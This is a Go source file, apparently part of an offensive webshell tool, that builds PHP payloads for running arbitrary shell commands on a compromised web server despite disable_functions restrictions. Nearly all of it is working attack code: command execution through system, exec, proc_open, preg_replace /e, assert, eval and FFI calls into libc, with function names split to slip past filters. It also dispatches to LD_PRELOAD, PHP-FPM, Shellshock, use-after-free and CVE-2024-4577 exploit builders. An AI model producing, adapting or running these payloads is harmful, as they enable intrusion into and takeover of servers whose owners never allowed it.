package bypass

import (
	"strings"
)

// MethodNeedsSO 表示该手法需要预先上传一个共享库。
func MethodNeedsSO(methodID string) bool {
	switch methodID {
	case "m_dl", "m_ldpreload", "m_iconv", "m_iconv1", "m_iconv2":
		return true
	}
	return false
}

// MethodNeedsExtensionSO 表示该手法需要用户提供与目标 PHP ABI 匹配的扩展 .so
// （不是 LD_PRELOAD 用的普通共享库），不能在未指定文件时自动下载默认 .so。
func MethodNeedsExtensionSO(methodID string) bool {
	return methodID == "m_fpm_ext"
}

// EmptyIsSuccess 表示 payload 已用成功标记/返回值自检：空回显只能是命令本身
// 没有输出，而不是手法失败。API 不应把这类空结果当成「手法不适用」。
func EmptyIsSuccess(methodID string) bool {
	switch methodID {
	case "m_fpm", "m_fpm_ext", "m_ldpreload", "m_modcgi", "m_ffi", "m_gcuaf", "m_jsonuaf", "m_btuaf",
		"m_filteruaf", "m_concat", "m_shock", "m_iconv", "m_iconv1", "m_iconv2", "m_imagick", "m_com",
		"m_pcntl", "m_imap", "m_expect", "m_cve20244577", "m_assert", "m_preg_e":
		return true
	}
	return false
}

// BuildPayload 为指定手法生成"执行一条命令"的 PHP 源码（不含 <?php）。
func BuildPayload(methodID, command string) string {
	return BuildPayloadWith(methodID, command, nil, "")
}

// BuildPayloadWith 在 BuildPayload 基础上带上远端共享库路径与 LD_PRELOAD 触发函数。
func BuildPayloadWith(methodID, command string, files []string, trigger string) string {
	cmdB64 := b64(command)
	// 所有手法共用一个黑名单守卫：老版本 PHP 调用被禁函数是 Fatal。
	php := phpGuard() + "$c=base64_decode('" + cmdB64 + "');"
	m := MethodByID(methodID)
	if m == nil {
		// 未知手法 / 空 id：system 兜底
		return php + "$f='system';if(__asp_f($f)){echo $f($c);}else{echo 'NO_FN';}"
	}
	switch m.ID {
	case "m_system":
		php += "if(__asp_f('system')){system($c);}else{echo 'NO_FN';}"
	case "m_exec":
		php += "if(!__asp_f('exec')){echo 'NO_FN';}else{$o=array();@exec($c,$o);echo implode(\"\\n\",$o);}"
	case "m_proc_open":
		// 注意：pipes 数组和进程句柄不能共用一个变量，否则 proc_open 的返回值会覆盖管道。
		php += "if(!__asp_f('proc_open')||!__asp_f('stream_get_contents')){echo 'NO_FN';}else{$d=array(0=>array('pipe','r'),1=>array('pipe','w'),2=>array('pipe','w'));$h=proc_open($c,$d,$pp);if(is_resource($h)){" +
			"$o=@stream_get_contents($pp[1]);@fclose($pp[1]);$o=@$o.@stream_get_contents($pp[2]);@fclose($pp[2]);@proc_close($h);echo $o;}else{echo 'NO_FN';}}"
	case "m_shell_exec":
		php += "if(__asp_f('shell_exec')){echo shell_exec($c);}else{echo 'NO_FN';}"
	case "m_passthru":
		php += "if(__asp_f('passthru')){passthru($c);}else{echo 'NO_FN';}"
	case "m_popen":
		php += "if(!__asp_f('popen')){echo 'NO_FN';}else{$h=popen($c,'r');if($h){echo stream_get_contents($h);pclose($h);}else{echo 'NO_FN';}}"
	case "m_backtick":
		php += "if(!__asp_f('shell_exec')){echo 'NO_FN';}else{$r=`$c`;echo is_array($r)?implode(\"\\n\",$r):$r;}"
	case "m_preg_e":
		// /e 的 replacement 会被当作代码执行，所以命令走 base64 字面量，
		// 绝不把原始命令拼进引号里（含引号就是 ParseError → HTTP 500）。
		// PHP 7+ 的 /e 已被移除，preg_replace 返回 null；用返回值自检，避免静默空回显。
		php += "if(!__asp_f('system')||!__asp_f('preg_replace')){echo 'NO_FN';}else{" +
			"$r=@preg_replace('/.*/e','sys'.'tem(base64_decode(\"" + cmdB64 + "\"))','x');if($r===null){echo 'NO_FN';}}"
	case "m_preg_cb":
		// create_function 生成的函数看不到外层变量，函数体里只能用 $m。
		php += "if(!__asp_f('system')||!__asp_f('create_function')||!__asp_f('preg_replace_callback')){echo 'NO_FN';}else{" +
			"$f=@create_function('$m','sy'.'stem($m[0]);');if(!$f){echo 'NO_FN';}else{@preg_replace_callback('/.*/s',$f,$c);}}"
	case "m_assert":
		// PHP 8 起 assert 不再对字符串求值；先跑一条自检断言，避免静默空回显被当成成功。
		// 再用 system 的返回值确认命令真的执行了（被 suhosin 之类拦截时返回 null/false）。
		php += "if(!__asp_f('assert')||!__asp_f('system')){echo 'NO_FN';}else{" +
			"$__ok='0';@assert('$__ok=\"1\";');" +
			"if($__ok!=='1'){echo 'NO_FN';}else{" +
			"$__r=null;@assert('$__r=sys'.'tem(base64_decode(\"" + cmdB64 + "\"));');" +
			"if($__r===null||$__r===false){echo 'NO_FN';}}}"
	case "m_cufa":
		php += "$s='sys'.'tem';if(!__asp_f($s)||!__asp_f('call_user_func_array')){echo 'NO_FN';}else{call_user_func_array($s,array($c));}"
	case "m_usort":
		// 单元素数组不会调用比较函数，至少给两个元素；回调可能被调用多次，
		// 用 static 标记保证命令只执行一次（否则有副作用的命令会跑两遍）。
		php += "if(!__asp_f('system')||!__asp_f('usort')||!__asp_f('create_function')){echo 'NO_FN';}else{" +
			"$f=@create_function('$x,$y','static $d=0;if(!$d){$d=1;sy'.'stem($x);}return 0;');if(!$f){echo 'NO_FN';}else{$a=array($c,$c);@usort($a,$f);}}"
	case "m_eval":
		php += "if(!__asp_f('system')){echo 'NO_FN';}else{@eval('sys'.'tem(base64_decode(\"" + cmdB64 + "\"));');}"
	case "m_ffi":
		// libc system() 在 mod_php 下写不到 HTTP 响应（返回 0 但输出丢失），
		// 优先用 popen+fread 直接捕获；解析不到 popen 时退回 system + 临时文件。
		// ffi.enable=preload/false 时 FFI::cdef 会抛异常，必须兜底避免 Fatal。
		php += "if(!class_exists('FFI')){echo 'NO_FFI';}else{" +
			"$__d='typedef struct _IO_FILE FILE;FILE *popen(const char*,const char*);int pclose(FILE*);unsigned long fread(void*,unsigned long,unsigned long,FILE*);';" +
			"$__o=null;" +
			"foreach(array('libc.so.6','') as $__l){if($__o!==null){break;}" +
			"try{$__f=$__l===''?FFI::cdef($__d):FFI::cdef($__d,$__l);" +
			"$__h=$__f->popen('{ '.$c.' ; } 2>&1','r');" +
			"if(!FFI::isNull($__h)){$__o='';$__b=FFI::new('char[8192]');" +
			"while(($__n=$__f->fread($__b,1,8192,$__h))>0){$__o.=FFI::string($__b,$__n);}" +
			"$__f->pclose($__h);}}catch(Throwable $e){}}" +
			"if($__o!==null){echo $__o;}else{" +
			"try{$__f=FFI::cdef('int system(const char *command);');" +
			"$__t='/tmp/.as'.getmypid().mt_rand();" +
			"$__f->system('{ '.$c.' ; } > '.$__t.' 2>&1');" +
			"if(__asp_f('file_get_contents')){echo @file_get_contents($__t);}" +
			"@unlink($__t);}catch(Throwable $e){echo 'NO_FFI';}}" +
			"}"
	case "m_dl":
		php += "$n='phpa'.'pi';if(__asp_f('dl')&&__asp_f($n)){echo $n($c);}else{echo 'NO_DL';}"
	case "m_ldpreload":
		so := ""
		if len(files) > 0 {
			so = files[0]
		}
		php += ldPreloadPayload(so, trigger)
	case "m_modcgi":
		name, scriptURL := "", ""
		if len(files) > 0 {
			name = strings.TrimSpace(files[0])
		}
		if len(files) > 1 {
			scriptURL = strings.TrimSpace(files[1])
		}
		if name == "" {
			// 调用方没给名字时用固定名，避免每条命令都新建脚本。
			name = ModCgiScriptName("aspartame-modcgi")
		}
		php += modCgiPayload(name, scriptURL)
	case "m_fpm":
		pw := ""
		if len(files) > 0 {
			pw = strings.TrimSpace(files[0])
		}
		php += fpmPayload(pw)
	case "m_fpm_ext":
		ext := ""
		if len(files) > 0 {
			ext = strings.TrimSpace(files[0])
		}
		php += fpmExtPayload(ext)
	case "m_gcuaf":
		php += gcUAFPayload()
	case "m_jsonuaf":
		php += jsonUAFPayload()
	case "m_btuaf":
		php += btUAFPayload()
	case "m_filteruaf":
		php += filterUAFPayload()
	case "m_concat":
		php += concatUAFPayload()
	case "m_pcntl":
		php += pcntlPayload()
	case "m_imap":
		php += imapPayload()
	case "m_expect":
		php += expectPayload()
	case "m_cve20244577":
		php += cve20244577Payload()
	case "m_shock":
		php += shellShockPayload(trigger)
	case "m_iconv", "m_iconv1", "m_iconv2":
		so := ""
		if len(files) > 0 {
			so = files[0]
		}
		php += iconvPayload(m.ID, so)
	case "m_com":
		php += comPayload()
	case "m_imagick":
		php += imageMagickPayload()
	case "m_procmem":
		php += "if(!__asp_f('fopen')){echo 'NO_MEM';}else{$f=fopen('/proc/self/mem','r');if($f){echo 'MEM_OK';fclose($f);}else{echo 'NO_MEM';}}"
	default:
		php += "echo 'UNKNOWN_METHOD';"
	}
	return php
}
